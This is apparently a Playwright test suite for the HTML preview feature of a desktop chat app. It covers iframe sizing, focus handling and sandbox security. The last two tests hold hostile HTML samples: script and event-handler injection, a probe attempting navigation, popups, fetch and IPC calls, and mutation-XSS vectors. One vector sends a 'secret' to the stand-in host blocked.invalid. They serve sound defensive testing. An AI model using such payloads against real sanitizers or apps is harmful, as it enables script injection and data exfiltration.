import { expect, test, type Page, type PlaywrightWorkerArgs } from "@playwright/test";
import { openVisualState } from "./capture";

const preview = `<style>
  body { margin: 0; background: #f3f7f6; color: #19483e; font: 16px system-ui }
  main { padding: 36px; min-height: 720px }
  h1 { font-size: 28px; margin: 0 0 16px }
</style>
<main><h1>Weekly activity</h1>
<svg width="280" height="130" viewBox="0 0 280 130">
  <path d="M0 120 L55 80 L110 96 L165 40 L220 54 L280 10" fill="none" stroke="#148670" stroke-width="5"/>
</svg></main>`;

async function openReply(page: Page, html: string, enabled = true, flags = "visualReplies") {
  const fence = "```html\n" + html + "\n```";
  const reply = "Use a root HTML entry in development:\n\n" + fence +
    "\n\n```xml\n<other/>\n```\n\n```html\n<p>unfinished";
  await page.route(/\/src\/harness\/fixtures\.ts(?:\?|$)/, async (route) => {
    const response = await route.fetch();
    const body = await response.text();
    const factory = /function message\([^)]*\) \{/;
    expect(body).toMatch(factory);
    await route.fulfill({ response, body: body.replace(factory, (start) => `${start}
      if (id === "markdown-assistant-1") content = ${JSON.stringify(reply)};
      if (id === "markdown-user-1") content = ${JSON.stringify("```html\n<b>User</b>\n```")};
    `) });
  });
  await openVisualState(page, "chat-active", enabled ? `flags=${flags}` : "");
}

test("HTML remains source by default", async ({ page }) => {
  await openReply(page, preview, false);
  await expect(page.locator(".markdown-body iframe")).toHaveCount(0);
  await expect(page.locator(".markdown-body code").filter({ hasText: "Weekly activity" })).toBeVisible();
});

test("a script-only HTML fence stays visible as code with previews enabled", async ({ page }) => {
  const script = '<script type="module" src="/src/harness/entry.ts"></script>';
  await openReply(page, script);
  await expect(page.locator(".markdown-body iframe")).toHaveCount(0);
  await expect(page.locator(".markdown-body code").filter({ hasText: script })).toBeVisible();
});

test("a short preview fits its paragraph without scrolling", async ({ page }) => {
  await openReply(page, "<p>Hello</p>");
  const frame = page.locator(".markdown-body iframe");
  const paragraph = frame.contentFrame().locator("p");
  await expect(paragraph).toHaveText("Hello");
  const cap = await page.evaluate(() => Math.min(innerHeight * 0.4, 480));
  await expect.poll(() => frame.evaluate((el) => el.clientHeight)).toBeLessThan(cap / 2);
  await expect.poll(() => paragraph.evaluate(() =>
    document.scrollingElement!.scrollHeight <= innerHeight,
  )).toBe(true);
});

test("a preview that grows after it loads keeps the transcript at its end", async ({ page }) => {
  await openReply(page, preview);
  const frame = page.locator(".markdown-body iframe");
  const cap = await page.evaluate(() => Math.round(Math.min(innerHeight * 0.4, 480)));
  await expect.poll(() => frame.evaluate((el) => el.clientHeight)).toBe(cap);
  await expect.poll(() => frame.evaluate((el) => {
    let scroller = el.parentElement;
    while (scroller && getComputedStyle(scroller).overflowY !== "auto") scroller = scroller.parentElement;
    return scroller ? scroller.scrollHeight - scroller.clientHeight - scroller.scrollTop : -1;
  })).toBeLessThanOrEqual(1);
  await expect(page.getByRole("button", { name: "Scroll to bottom" })).toHaveCount(0);
});

test("only finished assistant HTML has a keyboard accessible preview", async ({ page }) => {
  await openReply(page, preview);
  const frame = page.locator(".markdown-body iframe");
  await expect(frame).toHaveCount(1);
  await expect(frame).toHaveAttribute("title", "HTML preview");
  const main = frame.contentFrame().locator("main");
  await expect(main).toHaveCSS("color", "rgb(25, 72, 62)");
  const cap = await page.evaluate(() => Math.round(Math.min(innerHeight * 0.4, 480)));
  await expect.poll(() => frame.evaluate((el) => el.clientHeight)).toBe(cap);
  expect(await main.evaluate(() => {
    window.scrollTo(0, 100);
    const scrolled = window.scrollY > 0;
    window.scrollTo(0, 0);
    return scrolled;
  })).toBe(true);
  for (const text of ["<b>User</b>", "<other/>", "<p>unfinished"]) {
    await expect(page.locator(".markdown-body code").filter({ hasText: text })).toBeVisible();
  }
  const group = page.getByRole("group", { name: "HTML preview" });
  await group.locator("..").scrollIntoViewIfNeeded();
  await expect(group.locator("..")).toHaveScreenshot("visual-replies.png");
  const source = group.getByRole("button", { name: "Source" });
  await source.press("Enter");
  await expect(source).toHaveAttribute("aria-pressed", "true");
  await expect(page.locator(".markdown-body code").filter({ hasText: "Weekly activity" })).toBeVisible();
  await group.getByRole("button", { name: "Visual" }).press("Space");
  await expect(main).toBeVisible();
});

const reflow = "<style>body { margin: 0; font: 16px/24px system-ui } p { margin: 8px 12px }</style><p>" +
  "Reflowing words wrap with the window width. ".repeat(14) + "</p>";

async function followsContentWidth(page: Page) {
  await openReply(page, reflow);
  const frame = page.locator(".markdown-body iframe");
  await expect(frame.contentFrame().locator("p")).toBeVisible();
  const heights = () => frame.evaluate((el: HTMLIFrameElement) => ({
    frame: el.getBoundingClientRect().height,
    content: el.contentDocument!.documentElement.getBoundingClientRect().height,
  }));
  const fits = async () => {
    await expect.poll(async () => {
      const { frame, content } = await heights();
      return Math.abs(frame - content);
    }).toBeLessThanOrEqual(1);
    return (await heights()).frame;
  };
  const wide = await fits();
  await page.setViewportSize({ width: 900, height: 800 });
  const narrow = await fits();
  expect(narrow).toBeGreaterThan(wide);
  await page.setViewportSize({ width: 1280, height: 800 });
  expect(await fits()).toBe(wide);
}

test("a preview follows its content as the window narrows and widens", async ({ page }) => {
  await followsContentWidth(page);
});

async function inWebKit(
  playwright: PlaywrightWorkerArgs["playwright"],
  baseURL: string | undefined,
  run: (page: Page) => Promise<void>,
) {
  const browser = await playwright.webkit.launch();
  try {
    const page = await browser.newPage({
      baseURL,
      viewport: { width: 1280, height: 800 },
      colorScheme: "dark",
      locale: "en-US",
      reducedMotion: "reduce",
    });
    await run(page);
  } finally {
    await browser.close();
  }
}

// The app runs in WKWebView, which keeps the old frame viewport while the
// frame is measured. The suite runs in Chromium, so open WebKit here.
test("a preview follows its content width in WebKit too", async ({ playwright, baseURL }) => {
  await inWebKit(playwright, baseURL, followsContentWidth);
});

/** The chat itself has focus and shows the F6 ring. */
async function expectChatRing(page: Page) {
  const chat = page.locator('[data-pane-region="main"]');
  await expect(chat).toBeFocused();
  await expect.poll(() => chat.evaluate((region) => getComputedStyle(region, "::after").borderTopStyle)).toBe("solid");
}

async function leavesPreviewWithF6(page: Page) {
  await openReply(page, "<p>Hello</p>", true, "visualReplies,paneKeyboardNav");
  const composer = page.locator('[data-pane-region="composer"] textarea');
  const visual = page.getByRole("button", { name: "Visual", exact: true });
  const frame = page.locator(".markdown-body iframe");
  const focusedTag = () => page.evaluate(() => document.activeElement?.tagName);

  // Without the preview, the chat gives focus back to its last element.
  await visual.focus();
  await composer.click();
  await page.keyboard.press("Shift+F6");
  await expect(visual).toBeFocused();

  // A click, and the focus that a closed dialog gives back to the preview.
  for (const enter of [
    () => frame.contentFrame().locator("p").click(),
    () => frame.evaluate((element: HTMLIFrameElement) => element.focus()),
  ]) {
    await enter();
    await expect.poll(focusedTag).toBe("IFRAME");
    await composer.click();
    await expect(composer).toBeFocused();
    await page.keyboard.press("Shift+F6");
    await expectChatRing(page);
    await page.keyboard.press("F6");
    await expect(composer).toBeFocused();
    await page.keyboard.press("Shift+F6");
    await expectChatRing(page);
    await page.keyboard.press("Shift+F6");
    await expect(page.locator('[data-pane-region="tabs"] :focus')).toHaveCount(1);
    await page.keyboard.press("F6");
    await expectChatRing(page);
  }
}

test("F6 gives focus to the chat, not to its preview, and then leaves the chat", async ({ page }) => {
  await leavesPreviewWithF6(page);
  await page.screenshot({ path: test.info().outputPath("chat-after-preview.png") });
});

test("F6 leaves the chat after a click in the preview in WebKit too", async ({ playwright, baseURL }) => {
  await inWebKit(playwright, baseURL, leavesPreviewWithF6);
});

async function probe() {
  const blocked: string[] = [];
  const globals: Window & {
    __TAURI_INTERNALS__?: { invoke: (command: string) => Promise<unknown> };
  } = window;
  const attempts = {
    top: () => { if (window.top) window.top.location.href = "https://blocked.invalid/top"; },
    popup: () => window.open("https://blocked.invalid/popup"),
    fetch: () => fetch("https://blocked.invalid/fetch"),
    ipc: () => fetch("ipc://localhost/probe"),
    invoke: () => {
      if (!globals.__TAURI_INTERNALS__) throw new Error("No IPC bridge");
      return globals.__TAURI_INTERNALS__.invoke("probe");
    },
  };
  for (const [name, attempt] of Object.entries(attempts)) {
    try {
      if (await attempt() === null && name === "popup") blocked.push(name);
    } catch {
      blocked.push(name);
    }
  }
  return { blocked, tauri: "__TAURI__" in window || "__TAURI_INTERNALS__" in window };
}

test("hostile HTML cannot reach Halv, open a window or send requests", async ({ page }) => {
  const requests: string[] = [];
  await page.context().route("https://blocked.invalid/**", async (route) => {
    requests.push(route.request().url());
    await route.abort();
  });
  const pages = page.context().pages().length;
  await openReply(page, `<meta http-equiv="refresh" content="0;url=https://blocked.invalid/refresh">
    <link rel="preconnect" href="https://blocked.invalid">
    <img src="https://blocked.invalid/image" onerror="document.body.id='ran'">
    <a href="https://blocked.invalid/link">Link</a>
    <script>document.body.id='ran'; (${probe.toString()})();</script>`);
  const frame = page.locator(".markdown-body iframe");
  await expect(frame).toHaveAttribute("sandbox", "allow-same-origin");
  const body = frame.contentFrame().locator("body");
  await expect(body.locator("a")).toHaveText("Link");
  await expect(body.locator("a")).not.toHaveAttribute("href");
  await expect(body).not.toHaveAttribute("id", "ran");
  // Playwright bypasses the script ban. Same-origin injected code would have
  // DOM and storage access, so only probe the independent restrictions here.
  expect(await body.evaluate(probe)).toEqual({
    blocked: ["top", "popup", "fetch", "ipc", "invoke"],
    tauri: false,
  });
  expect(requests).toEqual([]);
  expect(page.context().pages()).toHaveLength(pages);
  await expect(page).toHaveURL(/ux-audit\.html\?state=chat-active/);
  await expect(page.getByRole("button", { name: "Visual", exact: true })).toBeVisible();
});

// Namespace confusion: the sanitized markup parses into a live meta refresh.
const mutations = [
  `<math><mtext><table><mglyph><style><meta http-equiv=refresh content="0;url=https://blocked.invalid/leak?secret=42">`,
  `<form><math><mtext></form><form><mglyph><style></math><meta http-equiv=refresh content="0;url=https://blocked.invalid/c">`,
];

test("markup that changes when the preview parses it stays as source", async ({ page }) => {
  const requests: string[] = [];
  await page.context().route("https://blocked.invalid/**", async (route) => {
    requests.push(route.request().url());
    await route.abort();
  });
  await openReply(page, preview);
  const results = await page.evaluate(async (vectors) => {
    const modulePath = "/src/visualReply.ts";
    const { staticMarkup } = await import(modulePath) as typeof import("../../src/visualReply.ts");
    return vectors.map((html) => staticMarkup(html));
  }, mutations);
  expect(results).toEqual([null, null]);
  for (const html of mutations) {
    await openReply(page, html);
    await expect(page.locator(".markdown-body iframe")).toHaveCount(0);
    await expect(page.getByRole("group", { name: "HTML preview" })).toHaveCount(0);
    await expect(page.locator(".markdown-body code").filter({ hasText: "blocked.invalid" })).toBeVisible();
  }
  expect(requests).toEqual([]);
  await expect(page).toHaveURL(/ux-audit\.html\?state=chat-active/);
});
